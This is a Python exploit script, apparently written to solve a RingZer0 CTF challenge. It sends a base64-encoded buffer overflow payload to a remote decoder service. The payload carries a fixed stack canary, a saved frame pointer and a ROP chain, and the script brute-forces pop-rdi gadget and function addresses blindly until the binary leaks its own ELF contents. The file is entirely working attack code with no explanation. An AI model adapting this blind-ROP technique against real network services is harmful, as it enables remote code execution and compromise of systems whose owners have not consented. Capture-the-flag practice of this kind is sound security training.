#!/usr/bin/env python3
import base64
import socket
import struct
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10234
OFF = 520
CANARY = bytes.fromhex("00ab31cca2ee43db")
RBP = 0x00007FFFF81869B0
STOP = 0x400D44


def tx(chain, timeout=0.6):
    payload = b"A" * OFF + CANARY + struct.pack("<Q", RBP)
    payload += b"".join(struct.pack("<Q", x) for x in chain)
    try:
        with socket.create_connection((HOST, PORT), timeout=2) as s:
            s.settimeout(2)
            data = b""
            while b"Please enter your base 64 string:" not in data:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
            s.sendall(base64.b64encode(payload) + b"\n")
            s.settimeout(timeout)
            out = b""
            while True:
                try:
                    chunk = s.recv(8192)
                except socket.timeout:
                    break
                if not chunk:
                    break
                out += chunk
                time.sleep(0.005)
            return out
    except Exception:
        return b""


def main():
    # Likely suffixes of the csu pop-r15;ret instruction and nearby accidental pop-rdi;ret gadgets.
    pop_rdi_candidates = [
        0x400d8b, 0x400d8c, 0x400d9b, 0x400d9c, 0x400dab, 0x400dac,
        0x400dbb, 0x400dbc, 0x400dcb, 0x400dcc, 0x400ddb, 0x400ddc,
        0x400deb, 0x400dec, 0x400dfb, 0x400dfc, 0x400e0b, 0x400e0c,
        0x400e1b, 0x400e1c, 0x400e2b, 0x400e2c, 0x400e3b, 0x400e3c,
        0x400e4b, 0x400e4c, 0x400e5b, 0x400e5c,
    ]
    funcs = list(range(0x400560, 0x400920, 0x10))
    print(f"baseline_len={len(tx([STOP], timeout=0.8))}", flush=True)
    for pop in pop_rdi_candidates:
        probe = tx([pop, 0x400000, STOP], timeout=0.35)
        if b"Thank you for using remote base64 decoder!" not in probe:
            continue
        print(f"POP {pop:#x}", flush=True)
        for func in funcs:
            out = tx([pop, 0x400000, func, STOP], timeout=0.8)
            if b"\x7fELF" in out or b"ELF" in out or len(out) > 650:
                print(f"HIT pop={pop:#x} func={func:#x} len={len(out)} hex={out[:80].hex()} tail={out[-160:].hex()}", flush=True)


if __name__ == "__main__":
    main()
